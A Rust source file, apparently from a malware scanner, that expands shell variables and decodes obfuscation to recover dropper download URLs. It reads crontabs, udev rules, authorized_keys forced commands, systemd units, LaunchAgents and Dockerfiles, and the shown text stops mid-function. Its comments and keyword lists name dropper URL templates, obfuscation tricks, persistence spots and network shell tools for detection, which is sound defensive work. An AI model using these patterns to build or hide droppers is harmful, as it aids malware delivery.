//! Bounded shell variable expansion for dropper download commands.
//!
//! Multi-architecture shell droppers routinely assign host/port or architecture
//! values in `VAR=val`, `case ... in ... esac` branches, `for X in ...` loops,
//! and helper functions (`dlbin "$B"`, `fetch .stage "$arch"`), then pass a
//! templated URL (`http://198.51.100.10:8080/bot.$X`, `"http://$SRV/$2"`,
//! `"$URL"`) to `curl`, `wget`, or `busybox wget`. Without expanding those
//! bindings, the template is either truncated to a bare directory or dropped as
//! an unexpanded placeholder.
//!
//! This pass walks the tree-sitter Bash AST in document order with strict caps
//! on visited nodes, tracked variables, function call depth, candidate values,
//! and emitted URLs, and emits concrete `RefKind::UrlFetch` references tagged
//! [`super::tag::AST_FETCH_CALL`].

use std::collections::HashMap;

use filefacts::tree_sitter::Node;
use filefacts::{ParsedFile, RefKind, Reference};

use crate::fetch::is_http_url;

use super::found::{self, Found};
use super::shell::tool_name;
use super::urls::{self, FetchTool};

/// Maximum AST nodes visited in one shell file (including helper calls).
const MAX_NODES: usize = 20_000;
/// Maximum distinct shell variables tracked per scope.
const MAX_VARS: usize = 64;
/// Maximum shell helper functions recorded per file.
const MAX_FUNCTIONS: usize = 16;
/// Maximum helper function invocations evaluated per file.
const MAX_FUNCTION_CALLS: usize = 32;
/// Maximum nesting depth of shell helper function invocations.
const MAX_CALL_DEPTH: usize = 2;
/// Maximum positional parameters (`$1`..`$9`) bound per function invocation.
const MAX_POSITIONAL_ARGS: usize = 9;
/// Maximum distinct candidate values retained per variable.
const MAX_VALUES_PER_VAR: usize = 16;
/// Maximum byte length of a single variable value or expanded URL.
const MAX_VALUE_LEN: usize = 256;
/// Maximum distinct variable expansions multiplied in one template node.
const MAX_VARS_IN_TEMPLATE: usize = 3;
/// Maximum concrete candidates produced from one expression or URL template.
const MAX_EXPANSIONS_PER_EXPR: usize = 16;
/// Maximum total expanded URLs emitted for one file.
const MAX_TOTAL_EXPANDED_URLS: usize = 64;

struct WalkState<'a> {
    bytes: &'a [u8],
    functions: HashMap<&'a str, Node<'a>>,
    offset_override: Option<u64>,
    emit_literals: bool,
    visited: usize,
    emitted: usize,
    fn_calls: usize,
}

/// Maximum file size scanned for standalone crontabs, udev rules, or SSH
/// `authorized_keys` forced commands.
const MAX_TEXT_CONFIG_BYTES: usize = 256 * 1024;

/// Scan standalone crontabs (`* * * * * [user] cmd`, `@reboot cmd`), Linux
/// `udev` `RUN+=`/`PROGRAM=` rules, and SSH `authorized_keys` `command="..."`
/// entries in `Shell`, `Text`, or `Unknown` files. Fast-rejects large or
/// NUL-bearing inputs and allocates nothing when no directive or cron schedule
/// matches. Returns `true` if the file matched one of those formats.
pub(super) fn scan_embedded_or_crontab(parsed: &ParsedFile<'_>, out: &mut Found<'_>) -> bool {
    let bytes = parsed.bytes();
    if out.is_full() || bytes.len() > MAX_TEXT_CONFIG_BYTES || bytes.contains(&0) {
        return false;
    }
    let Ok(text) = std::str::from_utf8(bytes) else {
        return false;
    };
    if scan_embedded_shell_directives(text, out) {
        return true;
    }
    if let Some(cleaned) = strip_crontab_prefixes(text) {
        let final_bytes = deobfuscate_shell_syntax(&cleaned).unwrap_or(cleaned);
        let reparsed = filefacts::OpenOptions::new()
            .file_type(filefacts::FileType::Shell)
            .open(&final_bytes);
        scan_with_options(&reparsed, None, true, out);
        return true;
    }
    false
}

/// Expand bounded shell variable bindings into concrete download URLs for
/// `curl`, `wget`, `fetch`, `busybox wget`, and inline interpreter calls.
/// Standalone crontabs are re-parsed with their schedule prefix blanked (same
/// byte length so offsets stay exact) so cron commands parse as shell ASTs.
/// Udev `RUN+=` rules, SSH `authorized_keys` `command="..."` entries, ANSI-C
/// `$'\x..'` hex-quoted commands, and brace-expanded downloaders are normalized
/// before walking.
pub(super) fn scan(parsed: &ParsedFile<'_>, out: &mut Found<'_>) {
    if scan_embedded_or_crontab(parsed, out) {
        return;
    }
    if let Some(deobf) = deobfuscate_shell_syntax(parsed.bytes()) {
        let reparsed = filefacts::OpenOptions::new()
            .file_type(filefacts::FileType::Shell)
            .open(&deobf);
        scan_with_options(&reparsed, None, true, out);
        return;
    }
    scan_with_options(parsed, None, false, out);
}

/// Scan `Exec=` / `TryExec=` directives in a freedesktop `.desktop` launcher.
pub(super) fn scan_desktop_entry(parsed: &ParsedFile<'_>, out: &mut Found<'_>) {
    scan_key_value_exec_lines(parsed.bytes(), &["exec", "tryexec"], out);
}

/// Scan `ProgramArguments` / `Program` entries in an XML macOS `.plist`
/// (LaunchAgent / LaunchDaemon), handling both `/bin/sh -c '<cmd>'` and
/// `/usr/bin/python3 -c '<code>'` shapes.
pub(super) fn scan_plist_program_args(parsed: &ParsedFile<'_>, out: &mut Found<'_>) {
    const MAX_PLIST_BYTES: usize = 256 * 1024;
    if out.is_full() || parsed.bytes().len() > MAX_PLIST_BYTES {
        return;
    }
    let Ok(text) = std::str::from_utf8(parsed.bytes()) else {
        return;
    };
    let Some(key_pos) = text.find("<key>ProgramArguments</key>") else {
        return;
    };
    let after_key = &text[key_pos..];
    let Some(arr_start_rel) = after_key.find("<array>") else {
        return;
    };
    let arr_body_start = key_pos + arr_start_rel + "<array>".len();
    let Some(arr_end_rel) = text[arr_body_start..].find("</array>") else {
        return;
    };
    let arr_body = &text[arr_body_start..arr_body_start + arr_end_rel];
    let mut strings: Vec<(u64, String)> = Vec::new();
    let mut rest = arr_body;
    let mut rel_off = arr_body_start;
    while let Some(open) = rest.find("<string>") {
        let content_start = open + "<string>".len();
        let Some(close) = rest[content_start..].find("</string>") else {
            break;
        };
        let raw_val = &rest[content_start..content_start + close];
        let decoded = unescape_xml_entities(raw_val);
        strings.push(((rel_off + content_start) as u64, decoded));
        let advance = content_start + close + "</string>".len();
        rel_off += advance;
        rest = &rest[advance..];
        if strings.len() >= 16 {
            break;
        }
    }
    if strings.is_empty() {
        return;
    }
    // Common LaunchAgent shapes: `[sh, -c, <shell snippet>]` or `[python3, -c, <py snippet>]`.
    let bin = strings[0]
        .1
        .rsplit('/')
        .next()
        .unwrap_or(strings[0].1.as_str());
    if strings.len() >= 3 && strings[1].1 == "-c" {
        let (off, snippet) = &strings[2];
        if matches!(bin, "sh" | "bash" | "dash" | "ash" | "zsh") {
            let final_bytes = deobfuscate_shell_syntax(snippet.as_bytes())
                .unwrap_or_else(|| snippet.as_bytes().to_vec());
            let reparsed = filefacts::OpenOptions::new()
                .file_type(filefacts::FileType::Shell)
                .open(&final_bytes);
            scan_with_options(&reparsed, Some(*off), true, out);
            return;
        }
        if matches!(bin, "python" | "python2" | "python3") {
            super::script_vars::scan_python_snippet(snippet, Some(*off), out);
            return;
        }
    }
    // Otherwise join args as a shell command line (`[curl, -fsSL, http://...]`).
    let joined = strings
        .iter()
        .map(|(_, s)| s.as_str())
        .collect::<Vec<_>>()
        .join(" ");
    let reparsed = filefacts::OpenOptions::new()
        .file_type(filefacts::FileType::Shell)
        .open(joined.as_bytes());
    scan_with_options(&reparsed, Some(strings[0].0), true, out);
}

fn unescape_xml_entities(s: &str) -> String {
    if !s.contains('&') {
        return s.to_owned();
    }
    s.replace("&amp;", "&")
        .replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&apos;", "'")
}

/// Extract `ENV`/`ARG` assignments and `RUN` shell bodies from a `Dockerfile`
/// and scan them with the bounded shell AST variable expander.
pub(super) fn scan_dockerfile_runs(parsed: &ParsedFile<'_>, out: &mut Found<'_>) {
    const MAX_DOCKERFILE_BYTES: usize = 256 * 1024;
    if out.is_full() || parsed.bytes().len() > MAX_DOCKERFILE_BYTES {
        return;
    }
    let Ok(text) = std::str::from_utf8(parsed.bytes()) else {
        return;
    };
    // Collapse Dockerfile `\` line continuations into logical instructions.
    let mut logical_lines: Vec<String> = Vec::new();
    let mut current = String::new();
    for raw_line in text.lines() {
        let trimmed = raw_line.trim();
        if current.is_empty() && (trimmed.is_empty() || trimmed.starts_with('#')) {
            continue;
        }
        if let Some(cont) = trimmed.strip_suffix('\\') {
            current.push_str(cont.trim_end());
            current.push(' ');
        } else {
            current.push_str(trimmed);
            logical_lines.push(std::mem::take(&mut current));
        }
    }
    if !current.is_empty() {
        logical_lines.push(current);
    }

    let mut script = String::new();
    let mut has_run = false;
    for line in logical_lines {
        let Some((instr, rest)) = line.split_once(char::is_whitespace) else {
            continue;
        };
        let rest = rest.trim();
        if instr.eq_ignore_ascii_case("ARG") || instr.eq_ignore_ascii_case("ENV") {
            if let Some((k, v)) = rest.split_once('=') {
                let k = k.trim();
                if is_ident(k) {
                    script.push_str(k);
                    script.push('=');
                    script.push_str(v.trim());
                    script.push('\n');
                }
            } else if let Some((k, v)) = rest.split_once(char::is_whitespace) {
                let k = k.trim();
                if is_ident(k) {
                    script.push_str(k);
                    script.push('=');
                    script.push_str(v.trim());
                    script.push('\n');
                }
            }
        } else if instr.eq_ignore_ascii_case("RUN") && !rest.starts_with('[') {
            // Skip `--mount=...` / `--network=...` BuildKit flags before the shell body.
            let mut body = rest;
            while body.starts_with("--") {
                match body.split_once(char::is_whitespace) {
                    Some((_, tail)) => body = tail.trim_start(),
                    None => {
                        body = "";
                        break;
                    }
                }
            }
            if !body.is_empty() {
                has_run = true;
                script.push_str(body);
                script.push('\n');
            }
        }
    }
    if !has_run {
        return;
    }
    let final_bytes =
        deobfuscate_shell_syntax(script.as_bytes()).unwrap_or_else(|| script.into_bytes());
    let reparsed = filefacts::OpenOptions::new()
        .file_type(filefacts::FileType::Shell)
        .open(&final_bytes);
    scan_with_options(&reparsed, None, false, out);
}

/// Extract quoted shell commands from Linux `udev` `RUN+=`/`PROGRAM=` rules or
/// SSH `authorized_keys` `command="..."` lines. Returns `true` if any were
/// recognized and scanned.
fn scan_embedded_shell_directives(text: &str, out: &mut Found<'_>) -> bool {
    const MAX_EMBEDDED_DIRECTIVES: usize = 32;
    if !(text.contains("command=")
        || text.contains("RUN")
        || text.contains("PROGRAM")
        || text.contains("IMPORT{program}"))
    {
        return false;
    }
    let mut seen = 0usize;
    let mut offset = 0usize;
    for raw_line in text.split_inclusive('\n') {
        let line_offset = offset as u64;
        offset += raw_line.len();
        if seen >= MAX_EMBEDDED_DIRECTIVES || out.is_full() {
            break;
        }
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        // Linux udev rule: `ACTION=="add", ..., RUN+="/bin/sh -c '...'"` or `IMPORT{program}="..."`
        if (trimmed.contains("ACTION==")
            || trimmed.contains("SUBSYSTEM==")
            || trimmed.contains("KERNEL==")
            || trimmed.contains("ATTR{")
            || trimmed.contains("ATTRS{")
            || trimmed.contains("ENV{")
            || trimmed.contains("DRIVERS=="))
            && let Some(cmd) = extract_quoted_directive(
                trimmed,
                &[
                    "RUN{program}+=",
                    "RUN{program}=",
                    "IMPORT{program}==",
                    "IMPORT{program}=",
                    "PROGRAM==",
                    "PROGRAM=",
                    "RUN+=",
                    "RUN=",
                ],
            )
        {
            seen += 1;
            let snippet = unwrap_shell_dash_c(&cmd).unwrap_or(cmd);
            let final_bytes = deobfuscate_shell_syntax(snippet.as_bytes())
                .unwrap_or_else(|| snippet.into_bytes());
            let reparsed = filefacts::OpenOptions::new()
                .file_type(filefacts::FileType::Shell)
                .open(&final_bytes);
            scan_with_options(&reparsed, Some(line_offset), true, out);
            continue;
        }
        // SSH authorized_keys forced command: `command="...",... ssh-ed25519 ...`
        if (trimmed.contains("ssh-rsa ")
            || trimmed.contains("ssh-ed25519 ")
            || trimmed.contains("ecdsa-sha2-")
            || trimmed.contains("sk-ssh-ed25519@")
            || trimmed.contains("sk-ecdsa-sha2-")
            || trimmed.contains("ssh-dss "))
            && let Some(cmd) = extract_quoted_directive(trimmed, &["command="])
        {
            seen += 1;
            let snippet = unwrap_shell_dash_c(&cmd).unwrap_or(cmd);
            let final_bytes = deobfuscate_shell_syntax(snippet.as_bytes())
                .unwrap_or_else(|| snippet.into_bytes());
            let reparsed = filefacts::OpenOptions::new()
                .file_type(filefacts::FileType::Shell)
                .open(&final_bytes);
            scan_with_options(&reparsed, Some(line_offset), true, out);
        }
    }
    seen > 0
}

fn extract_quoted_directive(line: &str, keys: &[&str]) -> Option<String> {
    for key in keys {
        let Some(pos) = line.find(key) else {
            continue;
        };
        let rest = &line[pos + key.len()..];
        let quote = rest.chars().next()?;
        if !matches!(quote, '"' | '\'') {
            continue;
        }
        let mut out = String::new();
        let mut chars = rest[1..].chars();
        while let Some(ch) = chars.next() {
            if ch == '\\' && quote == '"' {
                if let Some(next) = chars.next() {
                    out.push(next);
                }
            } else if ch == quote {
                return (!out.is_empty()).then_some(out);
            } else {
                out.push(ch);
            }
        }
    }
    None
}

/// Normalize ANSI-C hex-quoted shell tokens (`$'\x63\x75\x72\x6c'` -> `curl`)
/// and brace-expanded downloaders (`{curl,-fsSL,http://...}` -> `curl -fsSL http://...`)
/// so the standard shell AST walker recovers their fetch URLs.
fn deobfuscate_shell_syntax(bytes: &[u8]) -> Option<Vec<u8>> {
    let text = std::str::from_utf8(bytes).ok()?;
    let has_ansi_c = text.contains("$'\\x");
    let has_brace = text.contains("{curl,")
        || text.contains("{wget,")
        || text.contains("{fetch,")
        || text.contains("{busybox,");
    if !has_ansi_c && !has_brace {
        return None;
    }
    let mut s = text.to_owned();
    if has_ansi_c {
        s = decode_ansi_c_hex_quotes(&s);
    }
    if has_brace {
        s = expand_brace_downloaders(&s);
    }
    (s.as_bytes() != bytes).then(|| s.into_bytes())
}

fn decode_ansi_c_hex_quotes(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let mut rest = input;
    while let Some(pos) = rest.find("$'") {
        out.push_str(&rest[..pos]);
        let after = &rest[pos + 2..];
        let Some(end) = after.find('\'') else {
            out.push_str(&rest[pos..]);
            return out;
        };
        let inner = &after[..end];
        if inner.contains("\\x")
            && let Some(decoded) = decode_hex_escapes(inner)
        {
            out.push_str(&decoded);
        } else {
            out.push_str("$'");
            out.push_str(inner);
            out.push('\'');
        }
        rest = &after[end + 1..];
    }
    out.push_str(rest);
    out
}

fn decode_hex_escapes(inner: &str) -> Option<String> {
    let bytes = inner.as_bytes();
    let mut out = String::with_capacity(inner.len());
    let mut i = 0usize;
    let mut decoded_any = false;
    while i < bytes.len() {
        if bytes[i] == b'\\'
            && bytes.get(i + 1) == Some(&b'x')
            && let Some(hex_pair) = inner.get(i + 2..i + 4)
            && let Ok(val) = u8::from_str_radix(hex_pair, 16)
            && (0x20..=0x7e).contains(&val)
        {
            out.push(val as char);
            i += 4;
            decoded_any = true;
            continue;
        }
        let ch = inner[i..].chars().next()?;
        out.push(ch);
        i += ch.len_utf8();
    }
    decoded_any.then_some(out)
}

fn expand_brace_downloaders(input: &str) -> String {
    const PREFIXES: &[&str] = &["{curl,", "{wget,", "{fetch,", "{busybox,"];
    let mut out = String::with_capacity(input.len());
    let mut rest = input;
    // One pass over the braces: searching ahead for each prefix would scan to
    // the end of the file, for the absent ones, at every brace expanded.
    while let Some(pos) = rest.find('{') {
        out.push_str(&rest[..pos]);
        if !PREFIXES.iter().any(|p| rest[pos..].starts_with(p)) {
            out.push('{');
            rest = &rest[pos + 1..];
            continue;
        }
        let after = &rest[pos + 1..];
        let Some(close) = after.find('}') else {
            out.push_str(&rest[pos..]);
            return out;
        };
        let body = &after[..close];
        if !body.contains(['\n', '\r', '{']) {
            out.push_str(&body.replace(',', " "));
        } else {
            out.push('{');
            out.push_str(body);
            out.push('}');
        }
        rest = &after[close + 1..];
    }
    out.push_str(rest);
    out
}

/// Scan `ExecStart=` / `ExecStartPre=` / `ExecStartPost=` directives in a
/// systemd `.service` unit as shell commands (unwrapping `/bin/sh -c '...'`
/// wrappers when present) so downloaders, shell variables, inline `python -c`,
/// and backslash-obfuscated URLs are recovered with `ast-fetch-call`.
pub(super) fn scan_systemd_exec_lines(parsed: &ParsedFile<'_>, out: &mut Found<'_>) {
    scan_key_value_exec_lines(
        parsed.bytes(),
        &["execstart", "execstartpre", "execstartpost"],
        out,
    );
}

fn scan_key_value_exec_lines(bytes: &[u8], keys: &[&str], out: &mut Found<'_>) {
    const MAX_EXEC_LINES: usize = 16;
    let Ok(text) = std::str::from_utf8(bytes) else {
        return;
    };
    let mut seen = 0usize;
    let mut offset = 0usize;
    for raw_line in text.split_inclusive('\n') {
        let line_offset = offset as u64;
        offset += raw_line.len();
        if seen >= MAX_EXEC_LINES || out.is_full() {
            break;
        }
        let trimmed = raw_line.trim();
        let Some((key, val)) = trimmed.split_once('=') else {
            continue;
        };
        if !keys.contains(&key.trim().to_ascii_lowercase().as_str()) {
            continue;
        }
        let cmd = val
            .trim()
            .trim_start_matches(['-', '@', '+', '!', ':'])
            .trim();
        if cmd.is_empty() {
            continue;
        }
        seen += 1;
        let snippet = unwrap_shell_dash_c(cmd).unwrap_or_else(|| cmd.to_owned());
        let final_bytes =
            deobfuscate_shell_syntax(snippet.as_bytes()).unwrap_or_else(|| snippet.into_bytes());
        let reparsed = filefacts::OpenOptions::new()
            .file_type(filefacts::FileType::Shell)
            .open(&final_bytes);
        scan_with_options(&reparsed, Some(line_offset), true, out);
    }
}

fn unwrap_shell_dash_c(cmd: &str) -> Option<String> {
    let (head, rest) = cmd.split_once(char::is_whitespace)?;
    let bin = head.rsplit('/').next().unwrap_or(head);
    if !matches!(bin, "sh" | "bash" | "dash" | "ash" | "zsh") {
        return None;
    }
    let after_flag = rest.trim_start().strip_prefix("-c")?;
    let body = after_flag.strip_prefix(char::is_whitespace)?.trim();
    (!body.is_empty()).then(|| unquote_shell_snippet(body))
}

/// Expand shell variable bindings and literal downloaders inside decoded (e.g.
/// Base64/XOR) strings that look like shell downloaders, citing the enclosing
/// encoded run's offset.
pub(super) fn scan_decoded_string(text: &str, encoded_offset: u64, out: &mut Found<'_>) {
    const MAX_DECODED_SHELL_BYTES: usize = 64 * 1024;
    if out.is_full()
        || text.len() > MAX_DECODED_SHELL_BYTES
        || !(text.contains("http://") || text.contains("https://"))
        || !(text.contains("curl")
            || text.contains("wget")
            || text.contains("fetch")
            || text.contains("python"))
    {
        return;
    }
    let decoded = filefacts::OpenOptions::new()
        .file_type(filefacts::FileType::Shell)
        .open(text.as_bytes());
    scan_with_options(&decoded, Some(encoded_offset), true, out);
}

fn scan_with_options(
    parsed: &ParsedFile<'_>,
    offset_override: Option<u64>,
    emit_literals: bool,
    out: &mut Found<'_>,
) {
    if out.is_full() {
        return;
    }
    let Some(ast) = parsed.source_ast() else {
        return;
    };
    let mut state = WalkState {
        bytes: parsed.bytes(),
        functions: HashMap::new(),
        offset_override,
        emit_literals,
        visited: 0,
        emitted: 0,
        fn_calls: 0,
    };
    let mut vars: HashMap<&str, Vec<String>> = HashMap::new();
    walk_subtree(ast.tree.root_node(), &mut vars, &mut state, 0, out);
}

/// If `bytes` contains crontab schedule lines (`* * * * * [user] cmd` or
/// `@reboot [user] cmd`), replace each schedule prefix with ASCII spaces of
/// identical byte length so tree-sitter-bash parses the cron command as real
/// shell syntax without shifting any byte offsets.
fn strip_crontab_prefixes(text: &str) -> Option<Vec<u8>> {
    let mut out: Option<Vec<u8>> = None;
    let mut line_start = 0usize;
    for raw_line in text.split_inclusive('\n') {
        let line_len = raw_line.len();
        if let Some(prefix_len) = crontab_prefix_byte_len(raw_line) {
            let buf = out.get_or_insert_with(|| text.as_bytes().to_vec());
            if let Some(slice) = buf.get_mut(line_start..line_start + prefix_len) {
                slice.fill(b' ');
            }
        }
        line_start += line_len;
    }
    out
}

fn crontab_prefix_byte_len(line: &str) -> Option<usize> {
    let bytes = line.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() && matches!(bytes[i], b' ' | b'\t') {
        i += 1;
    }
    if !matches!(bytes.get(i), Some(b'@' | b'*' | b'0'..=b'9')) {
        return None;
    }
    let mut tokens: [(usize, &str); 7] = [(0, ""); 7];
    let mut count = 0usize;
    while i < bytes.len() && count < tokens.len() {
        while i < bytes.len() && matches!(bytes[i], b' ' | b'\t') {
            i += 1;
        }
        if i >= bytes.len() || matches!(bytes[i], b'\r' | b'\n' | b'#') {
            break;
        }
        let start = i;
        while i < bytes.len() && !matches!(bytes[i], b' ' | b'\t' | b'\r' | b'\n') {
            i += 1;
        }
        tokens[count] = (start, &line[start..i]);
        count += 1;
    }
    if count < 2 {
        return None;
    }
    let tokens = &tokens[..count];
    let first = tokens[0].1;
    let cmd_idx = if let Some(macro_name) = first.strip_prefix('@') {
        const MACROS: &[&str] = &[
            "reboot", "yearly", "annually", "monthly", "weekly", "daily", "midnight", "hourly",
        ];
        if !MACROS.iter().any(|m| macro_name.eq_ignore_ascii_case(m)) {
            return None;
        }
        1usize
    } else {
        if tokens.len() < 6 || !tokens[..5].iter().all(|(_, f)| is_cron_field(f)) {
            return None;
        }
        5usize
    };
    let next_tok = tokens.get(cmd_idx)?.1;
    if next_tok.starts_with('*')
        || next_tok
            .bytes()
            .all(|b| b.is_ascii_digit() || matches!(b, b'.' | b'-' | b','))
    {
        return None;
    }
    // System crontabs (`/etc/crontab`, `/etc/cron.d/*`) carry a user column
    // (such as `root`) between the schedule and the command.
    let final_cmd_idx = if tokens.len() > cmd_idx + 1 && looks_like_cron_user(next_tok) {
        cmd_idx + 1
    } else {
        cmd_idx
    };
    tokens.get(final_cmd_idx).map(|(start, _)| *start)
}

fn is_cron_field(field: &str) -> bool {
    let bytes = field.as_bytes();
    let Some(&first) = bytes.first() else {
        return false;
    };
    if bytes.len() > 20 || (!first.is_ascii_digit() && first != b'*') {
        return false;
    }
    let mut digit_run = 0usize;
    for &b in bytes {
        if b.is_ascii_digit() {
            digit_run += 1;
            if digit_run >= 3 {
                return false;
            }
        } else {
            digit_run = 0;
            if !matches!(b, b'*' | b'/' | b',' | b'-') {
                return false;
            }
        }
    }
    true
}

fn looks_like_cron_user(token: &str) -> bool {
    if token.contains(['/', '=', ';', '|', '&', '$', '(', ')', '"', '\'']) || token.starts_with('.')
    {
        return false;
    }
    let lower = token.to_ascii_lowercase();
    if matches!(
        lower.as_str(),
        "echo"
            | "printf"
            | "curl"
            | "wget"
            | "fetch"
            | "busybox"
            | "sh"
            | "bash"
            | "dash"
            | "zsh"
            | "ash"
            | "python"
            | "python2"
            | "python3"
            | "perl"
            | "ruby"
            | "php"
            | "node"
            | "nc"
            | "ncat"
            | "nohup"
            | "cd"
            | "rm"
            | "chmod"
            | "eval"
            | "exec"
            | "export"
            | "env"
            | "sudo"
            | "su"
            | "run-parts"
    ) {
        return false;
    }
    token
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-'))
}

/// Walk `root` iteratively in document order, updating `vars` and emitting
/// concrete fetch URLs. Helper function invocations recurse up to
/// [`MAX_CALL_DEPTH`] with freshly bound positional parameters (`$1`..`$9`).
fn walk_subtree<'a>(
    root: Node<'a>,
    vars: &mut HashMap<&'a str, Vec<String>>,
    state: &mut WalkState<'a>,
    call_depth: usize,
    out: &mut Found<'_>,
) {
    let mut stack = vec![root];
    while let Some(node) = stack.pop() {
        if state.visited >= MAX_NODES || state.emitted >= MAX_TOTAL_EXPANDED_URLS || out.is_full() {
            break;
        }
        state.visited += 1;

        match node.kind() {
            "function_definition" => {
                if state.functions.len() < MAX_FUNCTIONS
                    && let Some(name) = node
                        .child_by_field_name("name")
                        .and_then(|n| node_text(n, state.bytes))
                        .filter(|s| is_ident(s))
                    && let Some(body) = node.child_by_field_name("body")
                {
                    state.functions.insert(name, body);
                }
                // Defer scanning the function body until call sites supply its
                // positional parameters (`$1`, `$2`, ...).
                continue;
            }
            "variable_assignment" => {
                collect_assignment(node, state.bytes, vars);
                continue;
            }
            "for_statement" => {
                collect_for_values(node, state.bytes, vars);
                if let Some(body) = node.child_by_field_name("body") {
                    stack.push(body);
                }
                continue;
            }
            "command" => {
                let mut cursor = node.walk();
                for child in node.children(&mut cursor) {
                    if child.kind() == "variable_assignment" {
                        collect_assignment(child, state.bytes, vars);
                    }
                }
                if let Some(body) = lookup_function_call(node, state) {
                    if call_depth < MAX_CALL_DEPTH && state.fn_calls < MAX_FUNCTION_CALLS {
                        state.fn_calls += 1;
                        let mut fn_vars = vars.clone();
                        bind_positional_args(node, state.bytes, vars, &mut fn_vars);
                        walk_subtree(body, &mut fn_vars, state, call_depth + 1, out);
                    }
                } else {
                    state.emitted += collect_fetch_command(
                        node,
                        state.bytes,
                        vars,
                        state.offset_override,
                        state.emit_literals,
                        MAX_TOTAL_EXPANDED_URLS.saturating_sub(state.emitted),
                        out,
                    );
                }
                continue;
            }
            _ => {}
        }

        // Push children in reverse so the stack visits them in document order.
        let count = node.child_count();
        for idx in (0..count).rev() {
            if let Some(child) = node.child(idx) {
                stack.push(child);
            }
        }
    }
}

fn lookup_function_call<'a>(cmd: Node<'a>, state: &WalkState<'a>) -> Option<Node<'a>> {
    let name = cmd
        .child_by_field_name("name")
        .and_then(|n| node_text(n, state.bytes))?;
    state.functions.get(name).copied()
}

/// Bind positional parameters `"1"`..`"9"` in `fn_vars` from `cmd`'s arguments
/// evaluated against the caller's `caller_vars`.
fn bind_positional_args<'a>(
    cmd: Node<'a>,
    bytes: &'a [u8],
    caller_vars: &HashMap<&'a str, Vec<String>>,
    fn_vars: &mut HashMap<&'a str, Vec<String>>,
) {
    const POS_NAMES: [&str; MAX_POSITIONAL_ARGS] = ["1", "2", "3", "4", "5", "6", "7", "8", "9"];
    for name in POS_NAMES {
        fn_vars.remove(name);
    }
    let mut cursor = cmd.walk();
    for (idx, arg) in cmd
        .children_by_field_name("argument", &mut cursor)
        .take(MAX_POSITIONAL_ARGS)
        .enumerate()
    {
        let Some(&pos_name) = POS_NAMES.get(idx) else {
            break;
        };
        if let Some(values) = expand_node(arg, bytes, caller_vars) {
            for value in values {
                insert_var_value(fn_vars, pos_name, value);
            }
        }
    }
}

/// Record literal, array, or variable-expanded values from a `NAME=VALUE` assignment.
fn collect_assignment<'a>(
    node: Node<'a>,
    bytes: &'a [u8],
    vars: &mut HashMap<&'a str, Vec<String>>,
) {
    let Some(name_node) = node.child_by_field_name("name") else {
        return;
    };
    let Some(name) = node_text(name_node, bytes).filter(|s| is_ident(s)) else {
        return;
    };
    let Some(value_node) = node.child_by_field_name("value") else {
        return;
    };
    if value_node.kind() == "array" {
        let mut cursor = value_node.walk();
        for elem in value_node.named_children(&mut cursor) {
            if let Some(values) = expand_node(elem, bytes, vars) {
                for value in values {
                    insert_var_value(vars, name, value);
                }
            }
        }
        return;
    }
    let Some(values) = expand_node(value_node, bytes, vars) else {
        return;
    };
    for value in values {
        insert_var_value(vars, name, value);
    }
}

/// Record loop variable values from `for VAR in item1 item2 ...; do ...; done`.
fn collect_for_values<'a>(
    node: Node<'a>,
    bytes: &'a [u8],
    vars: &mut HashMap<&'a str, Vec<String>>,
) {
    let Some(var_node) = node.child_by_field_name("variable") else {
        return;
    };
    let Some(var_name) = node_text(var_node, bytes).filter(|s| is_ident(s)) else {
        return;
    };

    let mut collected = Vec::new();
    let mut cursor = node.walk();
    for item in node.children_by_field_name("value", &mut cursor) {
        if collected.len() >= MAX_VALUES_PER_VAR {
            break;
        }
        // Quoted or unquoted array expansion: `"${ARCHS[@]}"`, `${ARCHS[*]}`.
        if let Some(array_var) = array_expansion_var(item, bytes) {
            if let Some(bound) = vars.get(array_var) {
                for entry in bound {
                    if collected.len() >= MAX_VALUES_PER_VAR {
                        break;
                    }
                    if !entry.is_empty() && entry.len() <= MAX_VALUE_LEN {
                        collected.push(entry.clone());
                    }
                }
            }
            continue;
        }
        // Unquoted `$A` / `${A}` in a `for` list undergoes POSIX word splitting
        // (e.g. `ARCHS="x86_64 arm7"; for X in $ARCHS`).
        if let Some(src_var) = bare_var_ref(item, bytes) {
            if let Some(bound) = vars.get(src_var) {
                for entry in bound {
                    for word in entry.split_whitespace() {
                        if collected.len() >= MAX_VALUES_PER_VAR {
                            break;
                        }
                        if !word.is_empty() && word.len() <= MAX_VALUE_LEN {
                            collected.push(word.to_owned());
                        }
                    }
                }
            }
            continue;
        }
        if let Some(expanded) = expand_node(item, bytes, vars) {
            for val in expanded {
                if collected.len() >= MAX_VALUES_PER_VAR {
                    break;
                }
                if !val.is_empty() && val.len() <= MAX_VALUE_LEN {
                    collected.push(val);
                }
            }
        }
    }

    for value in collected {
        insert_var_value(vars, var_name, value);
    }
}

/// If `node` is `${NAME[@]}`, `${NAME[*]}`, `"${NAME[@]}"`, or `"${NAME[*]}"`,
/// return `NAME`.
fn array_expansion_var<'a>(node: Node<'a>, bytes: &'a [u8]) -> Option<&'a str> {
    let text = node_text(node, bytes)?;
    let inner = match node.kind() {
        "expansion" => text,
        "string" => text.strip_prefix('"')?.strip_suffix('"')?,
        _ => return None,
    };
    let body = inner.strip_prefix("${")?.strip_suffix('}')?;
    let name = body
        .strip_suffix("[@]")
        .or_else(|| body.strip_suffix("[*]"))?;
    is_ident(name).then_some(name)
}

/// Inspect one `command` node for `curl`, `wget`, or `busybox wget`, expanding
/// any target-position arguments that reference tracked shell variables.
fn collect_fetch_command<'a>(
    cmd: Node<'a>,
    bytes: &'a [u8],
    vars: &HashMap<&'a str, Vec<String>>,
    offset_override: Option<u64>,
    emit_literals: bool,
    budget: usize,
    out: &mut Found<'_>,
) -> usize {
    if budget == 0 {
        return 0;
    }
    let Some(name_node) = cmd.child_by_field_name("name") else {
        return 0;
    };
    let Some(name_raw) = node_text(name_node, bytes) else {
        return 0;
    };

    let mut cursor = cmd.walk();
    let args: Vec<Node<'a>> = cmd
        .children_by_field_name("argument", &mut cursor)
        .collect();
    if args.is_empty() {
        return 0;
    }

    let tool_id = tool_name(name_raw);
    let (tool, arg_slice, allow_protocolless): (&'static FetchTool, &[Node<'a>], bool) =
        match tool_id {
            "curl" => (&urls::CURL, &args, true),
